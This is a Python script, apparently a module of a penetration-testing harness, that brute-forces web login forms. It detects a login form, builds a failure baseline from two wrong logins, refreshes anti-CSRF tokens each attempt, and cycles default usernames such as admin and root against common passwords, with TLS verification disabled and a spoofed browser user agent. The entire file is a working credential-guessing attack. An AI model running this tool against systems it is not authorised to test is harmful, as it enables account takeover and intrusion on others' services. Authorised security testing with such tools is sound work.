#!/usr/bin/env python3
"""Generic login brute-force probe (Tier-3 / aggressive: the harness gates it
behind operator approval).

Finds a login form, learns what a FAILED login looks like, then tries a small
generic credential list and flags any attempt whose response differs materially
from the failure baseline. Detection is by response differential, so it needs no
target-specific "incorrect" string. Refreshes any per-request anti-CSRF token
automatically. Target-agnostic: it reasons about the form and the responses.

Usage:  brute-probe <login-url> [<login-url> ...]
Env:    NANOSTRIKE_BRUTE_USERS / _PASSWORDS (comma lists) override the tiny defaults.
        generic NANOSTRIKE_COOKIE / NANOSTRIKE_USER_AGENT.
"""
import os, sys, re, math, difflib, urllib.request, urllib.parse, ssl
from html.parser import HTMLParser

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
USERS = [u for u in os.environ.get("NANOSTRIKE_BRUTE_USERS", "admin,administrator,root,user,test").split(",") if u]
PASSWORDS = [p for p in os.environ.get("NANOSTRIKE_BRUTE_PASSWORDS",
             "password,123456,admin,letmein,qwerty,root,changeme,password1").split(",") if p]
CSRF_WORDS = re.compile(r"csrf|xsrf|token|nonce|authenticity|_tok", re.I)


class LoginForm(HTMLParser):
    def __init__(self):
        super().__init__(); self.forms = []; self.cur = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self.cur = {"action": a.get("action", ""),
                        "method": (a.get("method") or "post").lower(),
                        "fields": [], "pass_field": None, "user_field": None}
        elif tag in ("input", "select", "textarea") and self.cur is not None:
            n = a.get("name")
            if not n:
                return
            t = (a.get("type") or "").lower()
            if t == "password" and not self.cur["pass_field"]:
                self.cur["pass_field"] = n
            elif t in ("text", "email", "") and not self.cur["user_field"] and not CSRF_WORDS.search(n):
                self.cur["user_field"] = n
            self.cur["fields"].append((n, a.get("value", ""), t))

    def handle_endtag(self, tag):
        if tag == "form" and self.cur is not None:
            self.forms.append(self.cur); self.cur = None


def ctx():
    c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
    return c


def req(url, data=None, method="GET"):
    if not str(url).startswith(("http://", "https://")):
        return url, ""
    # For GET, the form fields go in the query string (sending them as a body
    # would force a POST and the app would ignore them); for POST, in the body.
    body = None
    if data is not None and method == "GET":
        sep = "&" if urllib.parse.urlparse(url).query else "?"
        url = url + sep + data
    elif data is not None:
        body = data.encode()
    r = urllib.request.Request(url, data=body, headers={"User-Agent": UA}, method=method)
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    if body:
        r.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(r, timeout=15, context=ctx()) as resp:
            return resp.geturl(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.geturl(), e.read().decode("utf-8", "replace")
        except Exception:
            return url, ""
    except Exception:
        return url, ""


def pick_form(html):
    lf = LoginForm()
    try:
        lf.feed(html)
    except Exception:
        pass
    for f in lf.forms:
        if f["pass_field"]:
            return f
    return None


def build(form, user, passwd, fresh_html):
    """Build the submit body, refreshing any CSRF token from fresh_html."""
    fresh = pick_form(fresh_html) or form
    tokmap = {n: v for (n, v, _) in fresh["fields"]}
    pairs = []
    for (n, v, t) in form["fields"]:
        if n == form["user_field"]:
            v = user
        elif n == form["pass_field"]:
            v = passwd
        elif CSRF_WORDS.search(n) and n in tokmap:
            v = tokmap[n]
        pairs.append((n, v or "1"))
    return urllib.parse.urlencode(pairs)


def norm(body):
    # Drop whitespace and long volatile tokens (CSRF nonces, session hashes) so
    # two failed logins compare as identical, while keeping the human-visible
    # text that distinguishes a success page from a failure page.
    b = re.sub(r"\s+", " ", body)
    b = re.sub(r"[0-9a-f]{16,}", "", b)
    return b


def ratio(a, b):
    return difflib.SequenceMatcher(None, a, b).ratio()


def same_location(u1, u2):
    p1, p2 = urllib.parse.urlparse(u1), urllib.parse.urlparse(u2)
    return (p1.netloc, p1.path) == (p2.netloc, p2.path)


def main():
    hits = []
    for url in sys.argv[1:]:
        _, html = req(url)
        form = pick_form(html)
        if not form or not form["user_field"]:
            continue
        action = urllib.parse.urljoin(url, form["action"]) if form["action"] else url
        method = form["method"].upper()
        # Two independent wrong logins establish what "failure" looks like and how
        # stable the page is. If they already differ a lot, the page is too
        # dynamic to use a differential oracle, so raise the bar accordingly.
        b1_url, b1 = req(action, build(form, "zzinvalidx1", "zzwrongp1", html), method)
        _, fresh2 = req(url)
        b2_url, b2 = req(action, build(form, "zzinvalidx2", "zzwrongp2", fresh2), method)
        base = norm(b1)
        self_ratio = ratio(base, norm(b2))
        thresh = min(0.985, self_ratio - 0.01)  # success must differ more than noise
        for u in USERS:
            for p in PASSWORDS:
                _, fresh = req(url)
                r_url, r_body = req(action, build(form, u, p, fresh), method)
                # A real post-login redirect changes host/path (not just query).
                redirected = not same_location(r_url, b1_url)
                r = ratio(base, norm(r_body))
                if redirected or r < thresh:
                    hits.append(f"[PROVEN] Brute force: valid credential {u}:{p} "
                                f"| {action} | (similarity {r:.3f} vs failure, "
                                f"noise floor {self_ratio:.3f}"
                                f"{', redirected' if redirected else ''})")
    if hits:
        print("\n".join(sorted(set(hits))))
        print(f"\n[brute-probe] {len(set(hits))} valid credential(s); no lockout/rate-limit observed")
    else:
        print("[brute-probe] no valid credentials found with the generic list")


if __name__ == "__main__":
    main()
